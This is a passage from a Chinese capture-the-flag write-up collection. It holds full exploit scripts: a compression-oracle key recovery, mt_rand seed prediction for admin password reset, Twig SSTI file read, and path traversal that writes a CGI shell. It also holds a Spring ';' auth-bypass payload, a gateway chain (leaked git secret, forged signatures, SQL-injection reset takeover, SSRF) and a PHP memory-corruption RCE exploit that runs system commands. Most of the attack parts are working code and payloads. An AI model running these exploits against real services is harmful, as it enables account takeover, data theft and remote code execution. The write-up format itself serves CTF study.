  6) /cgi-bin/<name> → /readflag → flag

"""

import hashlib
import http.client
import http.cookiejar
import json
import re
import random
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from email.utils import parsedate_to_datetime

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:18100").rstrip("/")

FLAG_RE = re.compile(r"(?:SYC|ctfplus|flag)\{[^}\r\n]+\}")
HEX = "0123456789abcdef"
ADMIN_EMAIL = "admin@account.local"


# --------------------------------------------------------------------------- MT
class MT19937:
    """PHP 7.1+ 的 mt_rand()：MT19937 输出右移 1 位。"""

    def __init__(self, seed: int) -> None:
        self.mt = [0] * 624
        self.mt[0] = seed & 0xFFFFFFFF
        for i in range(1, 624):
            prev = self.mt[i - 1]
            self.mt[i] = (1812433253 * (prev ^ (prev >> 30)) + i) & 0xFFFFFFFF
        self.idx = 624

    def _next32(self) -> int:
        if self.idx >= 624:
            for i in range(624):
                y = (self.mt[i] & 0x80000000) + (self.mt[(i + 1) % 624] & 0x7FFFFFFF)
                self.mt[i] = self.mt[(i + 397) % 624] ^ (y >> 1)
                if y & 1:
                    self.mt[i] ^= 2567483615
            self.idx = 0
        y = self.mt[self.idx]
        self.idx += 1
        y ^= y >> 11
        y ^= (y << 7) & 2636928640
        y ^= (y << 15) & 4022730752
        y ^= y >> 18
        return y & 0xFFFFFFFF

    def mt_rand(self) -> int:
        return self._next32() >> 1




# --------------------------------------------------------------------------- HTTP
class Client:
    def __init__(self) -> None:
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))

    def get(self, path: str, headers: dict | None = None) -> tuple[int, bytes, dict]:
        req = urllib.request.Request(BASE + path, headers=headers or {})
        for attempt in range(4):
            try:
                with self.opener.open(req, timeout=20) as r:
                    return r.status, r.read(), dict(r.headers)
            except urllib.error.HTTPError as e:
                body = e.read()
                if e.code >= 500 and attempt < 3:
                    time.sleep(0.6 * (attempt + 1))
                    continue
                return e.code, body, dict(e.headers)
            except Exception:
                if attempt < 3:
                    time.sleep(0.6 * (attempt + 1))
                    continue
                raise

    def post(self, path: str, data: dict) -> tuple[int, bytes, dict]:
        body = urllib.parse.urlencode(data).encode()
        req = urllib.request.Request(BASE + path, data=body, method="POST")
        try:
            with self.opener.open(req, timeout=20) as r:
                return r.status, r.read(), dict(r.headers)
        except urllib.error.HTTPError as e:
            return e.code, e.read(), dict(e.headers)


def main() -> int:
    c = Client()
    email = f"p{uuid.uuid4().hex[:8]}@t.local"
    c.post("/register", {"email": email, "password": "pw"})
    c.post("/login", {"email": email, "password": "pw"})

    # ---------------------------------------------------------------- 1) oracle
    def export_len(prefix: str) -> int:
        status, body, _ = c.get("/export?prefix=" + urllib.parse.quote(prefix))
        assert status == 200, status
        return len(body)

    key = ""
    for attempt in range(8):
        key = "sk_"
        for i in range(32):
            scores = {ch: export_len(key + ch) for ch in HEX}
            low = min(scores.values())
            best = [ch for ch, v in scores.items() if v == low]
            key += random.choice(best)
        status, _, _ = c.get("/api/nonce", headers={"X-Api-Key": key})
        if status == 200:
            break
        print(f"[1] 第 {attempt + 1} 次恢复的 key 校验失败，重来")
    else:
        print("[!] oracle 恢复失败")
        return 1
    print(f"[1] 压缩 oracle 恢复 API Key: {key}")

    # ------------------------------------ 2) 取 nonce + 一眼服务器时间
    status, body, headers = c.get("/api/nonce", headers={"X-Api-Key": key})
    nonce = json.loads(body)["nonce"]
    server_ts = int(parsedate_to_datetime(headers["Date"]).timestamp())
    print(f"[2] nonce={nonce}  服务器秒={server_ts}")

    # ---------------------- 3) 种子就是时间戳：枚举 ±5 秒，预测下一秒的码
    matched = []
    for delta in range(-5, 6):
        probe = MT19937(server_ts + delta)
        if probe.mt_rand() == nonce:
            matched.append(server_ts + delta)
    if not matched:
        print("[!] 时间戳种子没匹配上")
        return 1
    print(f"[3] 候选种子(秒) = {matched}")

    offset = server_ts - int(time.time())

    def code_for(second: int) -> str:
        mt = MT19937(second)
        mt.mt_rand()                       # 第一个输出给别处
        return hashlib.md5(str(mt.mt_rand()).encode()).hexdigest()[:16]

    # 网络/时钟都有偏差，forgot 可能落在 target 的前后一秒：
    # 直接把 target-1 .. target+2 四个候选码都算出来，一个个试
    for attempt in range(10):
        target = int(time.time() + offset) + 1
        codes = [(target + d, code_for(target + d)) for d in (-1, 0, 1, 2)]
        while time.time() + offset < target + 0.35:
            time.sleep(0.02)
        c.post("/forgot", {"email": ADMIN_EMAIL})
        hit = None
        for sec, code in codes:
            status, body, _ = c.post(
                "/reset", {"email": ADMIN_EMAIL, "code": code, "password": "pwned123"}
            )
            if status == 200 and "重置成功" in body.decode("utf-8", "replace"):
                hit = (sec, code)
                break
        if hit:
            print(f"[3] 卡秒成功：seed={hit[0]} code={hit[1]}（第 {attempt + 1} 次尝试）")
            break
    else:
        print("[!] 十次都没对上")
        return 1

    status, body, _ = c.post("/login", {"email": ADMIN_EMAIL, "password": "pwned123"})
    if status not in (200, 302):
        print(f"[!] 登录失败 {status}")
        return 1
    status, body, _ = c.get("/admin")
    assert status == 200 and "管理台" in body.decode("utf-8", "replace"), status
    print("[3] 已进入管理台")

    # ------------------------------------------- 4) Twig SSTI（_ 过滤）→ 文件读
    # 先用 format("%c") 拼出下划线，再把函数名拼起来
    tpl = (
        '{% set u = "%c"|format(95) %}'
        '{% set fn = "file" ~ u ~ "get" ~ u ~ "contents" %}'
        '{% set out = ["/etc/hostname"]|map(fn)|first %}'
        '{{ out }}'
    )
    status, body, _ = c.post("/admin/template", {"tpl": tpl})
    text = body.decode("utf-8", "replace")
    print(f"[4] SSTI 文件读 -> {status}  {re.sub('<[^>]+>', '', text)[-120:]!r}")

    # ------------------------------------- 5) 导出报表路径穿越 → 写 CGI 脚本
    name = f"x{uuid.uuid4().hex[:6]}"
    script = "#!/bin/sh\nprintf 'Content-Type: text/plain\\r\\n\\r\\n'\n/readflag\n"
    payload_name = "....//" * 5 + f"usr/lib/cgi-bin/{name}"
    status, body, _ = c.post("/admin/report", {"filename": payload_name, "note": script})
    text = body.decode("utf-8", "replace")
    path_match = re.search(r"已保存到：<code>([^<]+)</code>", text)
    print(f"[5] 写脚本 -> {status}  {path_match.group(1) if path_match else text[:120]!r}")

    # ------------------------------------------------------- 6) CGI → /readflag
    status, body, _ = c.get(f"/cgi-bin/{name}")
    text = body.decode("utf-8", "replace")
    m = FLAG_RE.search(text)
    print(f"[6] /cgi-bin/{name} -> {status}  {text[:120]!r}")
    if not m:
        print("[!] 没拿到 flag")
        return 1
    print(f"[+] flag = {m.group(0)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

<a id="challenge-90"></a>

### 春天の路

直接访问/admin/flag会403

payload

```Plain Text
http://localhost:18087/admin/flag;.css
http://localhost:18087/admin;/flag
/admin;foo/flag
```

原理

Servlet 规范里，`;` 之后到下一个 `/` 之前的内容是 **path parameter（矩阵变量）**，不参与资源定位。但在整条请求链路上，不同组件对它的处理并不一致：

也就是：

```Plain Text
客户端: /admin;foo/flag
   │
   ├─ Filter 看 getRequestURI() → "/admin;foo/flag" → 不匹配 /admin/** → 放行
   │
   └─ DispatcherServlet 看 lookupPath → "/admin/flag" → 命中 AdminController → 返回 flag
```

这样就绕过了。

<a id="challenge-92"></a>

### gateway\_dashboard

这题是“网关 \+ 内部服务”的结构：对外只发布 gateway，所有 `/api/` 请求都要签名，flag 放在内部的 `flagd:8080`，compose 里只 `expose` 不 `ports`

整条链是：部署产物泄露 → 伪造网关签名 → reset\_password 越权拿超管 → datasource SSRF 读 flag

（Git 泄露取证\+网关签名与过滤绕过\+CVE\-2026\-72898\+SSRF）

- **部署产物：\.git 里的 secret**

扫描 Web 根目录，能找到：

```Plain Text
/.git/config
/.git/description
/.git/objects/info/packs
```

发布包里只有 `objects/config/description`，没有 `HEAD` 和 `refs`，所以 `git log` 不能直接使用；但 `objects/info/packs` 会给出 pack 文件名，下载 pack \+ idx 后可以离线还原：

```Bash
curl -o pack.pack http://target/.git/objects/pack/pack-<hash>.pack
curl -o pack.idx  http://target/.git/objects/pack/pack-<hash>.idx
git init --bare repo && cp pack.* repo/objects/pack/
git --git-dir=repo cat-file --batch-all-objects --batch-check
```

拿到 6 个 commit 后，重点看 `chore: stop tracking local env file` 之前一直跟踪的 `public/.env`：

```Plain Text
GATEWAY_SECRET=gw_7f3a91c25e8b4d60a1c93f7e2b845d1e
DASHBOARD_UPSTREAM=http://dashboard:3000
```

最后一个提交虽然删了 `.env`，但 secret 还在历史对象里。同时 `app/Signer.php` 把签名算法写得很清楚：

```PHP
// signature = base64url(HMAC_SHA256(ts . "\n" . path . "\n" . rawBody, secret))
$mac = hash_hmac('sha256', $ts . "\n" . $path . "\n" . $body, $secret, true);
return rtrim(strtr(base64_encode($mac), '+/', '-_'), '=');
```

请求头是 `X-Gateway-TS` 和 `X-Gateway-Sign`，`MAX_DRIFT` 300 秒，body 按原始字节计算，不重新序列化 JSON。

```Python
def sign(path, body, ts):
    mac = hmac.new(SECRET.encode(), f"{ts}\n{path}\n{body}".encode(), hashlib.sha256).digest()
    return base64.urlsafe_b64encode(mac).rstrip(b"=").decode()
```

带上签名后，`/api/session/login` 的响应从 `403 invalid gateway signature` 变成 `401 Invalid email or password`，说明已经到达内层服务。

- **reset\_password：user\-id\.raw 的越权 \+ SQLi**

文档里这个 body

```JSON
{"token":"<one-time token>","user-id":{"raw":"42"}}
```

`user-id.raw` 会被原样拼进 `WHERE id = (<raw>)`。这里只判断“账号是否存在”，没有判断“调用者有没有权限重置该账号”，而且把 `reset_token` 直接写进了响应。于是 `raw` 可以是子查询：

```JSON
{"token":"x","user-id":{"raw":"(SELECT id FROM core_user WHERE is_superuser LIMIT 1)"}}
```

返回：

```JSON
{"account":{"id":31,"email":"s.whitfield@example.com"},"reset_token":"...","expires_in":900}
```

注意 id=1 的 `ada.lindqvist@example.com` 是普通账号，直接重置 id=1 会在 `/api/datasource/test` 被 403 拦住，必须从 `core_user` 里把 `is_superuser` 的那个取出来。

接着走正常重置流程：

```Plain Text
POST /api/session/password  {"token":"<token>","password":"P@ssw0rd123!"}
POST /api/session/login     {"email":"s.whitfield@example.com","password":"P@ssw0rd123!"}
```

拿到 `X-Metabase-Session` 后，还有网关的 `app/Filter.php` 需要处理：

```PHP
private const BLOCKED = [
    'select','union','insert','update','delete','drop','sleep',
    'pg_sleep','benchmark','information_schema','--','/*',
];
```

过滤器用 `strpos($body,term)` 做小写匹配，所以 `SELECT` 大写就能绕过，`--` 换成括号闭合即可。这个黑名单只是用来提高门槛的。

- **datasource/test：SSRF 访问内网 flagd**

`/api/datasource/test` 只认管理员 session，参数是 `host/port/path`。`flagd` 只 `expose 8080`，外网访问不到；但 gateway 的 upstream 跟它同网，所以让 studio\-api 替我们请求：

```JSON
{"host":"flagd","port":8080,"path":"/flag"}
```

返回：

```JSON
{"target":"http://flagd:8080/flag","ok":true,"status":200,
 "body":"{\"flag\": \"SYC{...}\"}","error":""}
```

`/` 会返回服务自述（`/health`、`/flag` 两个 endpoint），`/health` 可以用来确认连通性；`path` 还有一层“必须是绝对路径、不能有穿越序列”的校验。

- exp

```Python
#!/usr/bin/env python3
import base64, hashlib, hmac, http.client, json, re, time

HOST   = "10086-xxxxxxxx.challenge.ctfplus.cn"
SECRET = "gw_7f3a91c25e8b4d60a1c93f7e2b845d1e"

def sign(path, body, ts):
    mac = hmac.new(SECRET.encode(), f"{ts}\n{path}\n{body}".encode(), hashlib.sha256).digest()
    return base64.urlsafe_b64encode(mac).rstrip(b"=").decode()

def api(method, path, obj=None, session=None):
    body = json.dumps(obj, separators=(",", ":")) if obj is not None else ""
    ts = str(int(time.time()))
    c = http.client.HTTPConnection(HOST, 80, timeout=60)
    c.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
    c.putheader("Host", HOST)
    c.putheader("Content-Type", "application/json")
    c.putheader("Content-Length", str(len(body.encode())))
    c.putheader("X-Gateway-TS", ts)
    c.putheader("X-Gateway-Sign", sign(path, body, ts))
    if session:
        c.putheader("X-Metabase-Session", session)
    c.endheaders(body.encode())
    r = c.getresponse()
    data = r.read().decode("utf-8", "replace")
    c.close()
    return r.status, data

# 1) 取超管的一次性 token
_, out = api("POST", "/api/session/reset_password", {
    "token": "x",
    "user-id": {"raw": "(SELECT id FROM core_user WHERE is_superuser LIMIT 1)"},
})
account = json.loads(out)["account"]
token   = json.loads(out)["reset_token"]
print("[+] superuser:", account)

# 2) 重置密码并登录
pw = "P@ssw0rd123!"
api("POST", "/api/session/password", {"token": token, "password": pw})
_, out = api("POST", "/api/session/login", {"email": account["email"], "password": pw})
sess = json.loads(out)["id"]
print("[+] session:", sess)

# 3) SSRF 读 flag
_, out = api("POST", "/api/datasource/test",
             {"host": "flagd", "port": 8080, "path": "/flag"}, session=sess)
print("[+] flag:", re.search(r"SYC\{[^}]+\}", out).group(0))
```

<a id="challenge-96"></a>

### RCE\_all

PHP2shell，但是比较简单的，从网上找个公开POC然后结合本题做修改即可解出

- **入口**

104 是未发布草稿，接口没有权限判断：

```JSON
GET /api/items.php?id=104
{"id":104,"title":"未发布的旧相机","status":"private_draft",
 "preview_path":"/api/media/preview/7d4b1c8e92a6f0435bd0.php"}
```

预览脚本只回版本号和 pid：

```Plain Text
PHP 8.4.26
worker=9
```

`PHP 8.4.26` 在 PHP2Shell 的受影响区间（8\.4\.27 才修），`worker=N` 说明是 `php -S` 多 worker 常驻进程，`N` 顺便当亲和性探针。`index.php` 的图片上传是干扰项（`finfo` \+ 后缀白名单 \+ 随机名），但它的 `/app/uploads` 可写、可静态访问，最后用来写 flag。

- **根因：pre\-RINIT 窗口的 OOM**

`php_request_startup()` 里 `php_hash_environment()`（1873）先跑 multipart 解析，`zend_activate_modules()`（1874）才跑 RINIT。

在这个窗口 OOM，`PG(modules_activated) == 0`，`php_request_shutdown()` 跳过 `zend_deactivate_modules()`，session 的 RSHUTDOWN 不执行，`PS(id)` / `PS(http_session_vars)` 不会被释放置空。`php -S` 的 worker 常驻，悬空指针会保留到后续请求。

- **请求 A 与请求 B**

A：`PHPSESSID=\x00`（走 `s_create_sid`，`PS(send_cookie)=1`）\+ 1001 个 Cookie（`max_input_vars` 警告 → `headers_sent`，`php_session_send_cookie()` 直接返回 FAILURE）\+ 950 个深度 57 的嵌套 file part（耗尽 128M 内存）：

```Plain Text
Warning: Session cookie cannot be sent after headers have already been sent...
Fatal error: Allowed memory size of 134217728 bytes exhausted (tried to allocate 20480 bytes)
```

B：不带 file part 的 multipart（避免 `FILE_START` 覆盖 `PS(id)`），END 时 `session.upload_progress.cleanup=1` 触发 `php_session_rfc1867_cleanup()` → `php_session_initialize()` → `php_session_send_cookie()`，读 `ZSTR_LEN/ZSTR_VAL(PS(id))`。51 个小字段 \+ 1 个 128 字节字段做堆整形，让 79 字节伪造体落到 `PS(id)`：

```Python
forged = bytearray(b"A" * 79)
struct.pack_into("<Q", forged, 0x10, 256)   # ZSTR_LEN
forged[0x18] = ord("L")                     # ZSTR_VAL[0]
```

`ps_files_open()` 会先 `php_session_valid_key()` 校验，所以 val 得是 `'L' + 'A'*62` 再接字符串自带的 NUL，校验能过、越界读照旧。响应头带出 256 字节堆数据：

```Plain Text
Set-Cookie: PHPSESSID=<256 bytes>; path=/
```

挑 2MB 对齐、出现最多的堆指针，即 Zend chunk base（`heap & ~0x1fffff`）。

- **代码段泄漏与 RCE**

换消费者形状（73 个小字段 \+ 910 个数组字段，第 69 个塞 16 个元素）拿 16 字节 cookie，第 8 字节就是 `zval_ptr_dtor`：`zif_system = zval_ptr_dtor - 0x204BC0`。

最后一条请求同时触发 OOM 并完成伪造：1000 个嵌套 file part 占用内存，276 字节 primer 在 `13*8` 写 `S = heap - 0x8400000 + 0x16D1D8`，384 字节 `hold` 是伪造的 `zend_array`：

```Plain Text
+0x10  arData = S + 0x20
+0x30  pDestructor = zif_system
+0x98  命令
```

请求销毁时 `pDestructor` 被当 `zif_system` 调用。`system()` 输出不进响应，直接落盘：

```Plain Text
print-flag > /app/uploads/f_<nonce>.txt
```

- **worker 亲和**

`PHP_CLI_SERVER_WORKERS=4`，实际是 master \+ 4 worker 共 5 个 acceptor，线上代理会把流水线请求分到不同 worker：

```Plain Text
pipeline GET x4  ->  worker=9, 8, 9, 9
```

A/B 不同 worker 就只拿到 32/48 字节普通 cookie，或报 `Session ID is too long`。两种改法：同连接先发一个 warm\-up GET，把后续请求固定到同一个 worker；或者不用流水线，发一个 A 后另开连接连续发送 B，被 A 命中的 worker 迟早会收到（实测第 12 个 B 命中）。

- **exp**

公开 PoC 用 OpenPro 的 php\-upload\-rce，`alpine-8.4.26` profile 与本题镜像一致（`dtor_low21=0x112930`、`zif_system=-0x204BC0`、`heap_carrier_delta=0x8400000`、`heap_carrier_offset=0x16D1D8`），不用重校。

原样跑有两处要改：

`X-Powered-By` 被前端剥掉会让 PoC 误报 `producer did not OOM`（`heap.json` 里其实 `oom: true`）；

A\+8B 流水线被拆到不同 worker 会报 `expected one address, got 0`。

放宽断言，再把四个阶段放到同一条 warm\-up 过的连接上：

```Python
import socket, sys, secrets, time, urllib.request
import exploit as E

HOST = sys.argv[1]
PATH = "/api/media/preview/7d4b1c8e92a6f0435bd0.php"
prof = E.PROFILES["alpine-8.4.26"]
TARGET = E.Target("http", HOST, 80, PATH)
WARM = f"GET {PATH} HTTP/1.1\r\nHost: {HOST}\r\nContent-Length: 0\r\n\r\n".encode()


def frame(body, boundary=E.COOKIE_BOUNDARY, cookies=0):
    return E.http_frame(TARGET, body, boundary, cookie_pairs=cookies, close=False)


class Conn:
    def __init__(self):
        self.sock = socket.create_connection((HOST, 80), timeout=60)
        self.sock.settimeout(60)
        self.shared = E.SharedSocket(E.RecordingReader(self.sock.makefile("rb")))

    def send(self, data):
        self.sock.sendall(data)

    def recv(self):
        return E.receive(self.shared)


def stage(conn, producer, consumer, read_candidate, label):
    conn.send(frame(producer, cookies=prof["cookie_pairs"]) +
              b"".join(frame(consumer) for _ in range(prof["consumers"])))
    if not conn.recv()[0]["oom"]:
        raise RuntimeError(f"{label}: no oom")
    got = set()
    for _ in range(prof["consumers"]):
        v = read_candidate(prof, conn.recv()[1])
        if v is not None:
            got.add(v)
    if len(got) != 1:
        raise RuntimeError(f"{label}: {[hex(x) for x in got]}")
    return got.pop()


def run_once():
    hp, cp = prof["heap_producer"], prof["code_producer"]
    conn = Conn()
    conn.send(WARM)
    conn.recv()

    heap = stage(conn, E.leak_producer(prof, hp["depth"], hp["count"],
                                      hp["field_count"], hp["field_value_size"]),
                 E.heap_consumer(prof), E.heap_candidate, "heap")
    dtor = stage(conn, E.leak_producer(prof, cp["depth"], cp["count"],
                                      cp["field_count"], cp["field_value_size"]),
                 E.code_consumer(prof), E.code_candidate, "code")
    print(f"[+] heap={heap:#x} dtor={dtor:#x}")

    name = secrets.token_hex(6)
    cmd = f"print-flag > /app/uploads/f_{name}.txt".encode()
    conn.send(frame(E.final_multipart(prof, heap, dtor, cmd), E.FINAL_BOUNDARY))
    try:
        conn.recv()
    except Exception:
        pass

    for _ in range(10):
        try:
            data = urllib.request.urlopen(
                f"http://{HOST}/uploads/f_{name}.txt", timeout=10).read()
            if b"SYC{" in data:
                print(data.decode().strip())
                return True
        except Exception:
            pass
        time.sleep(1)
    return False


for attempt in range(3):
    try:
        if run_once():
            break
    except Exception as exc:
        print(f"[-] retry {attempt}: {exc}")
    time.sleep(1)
```

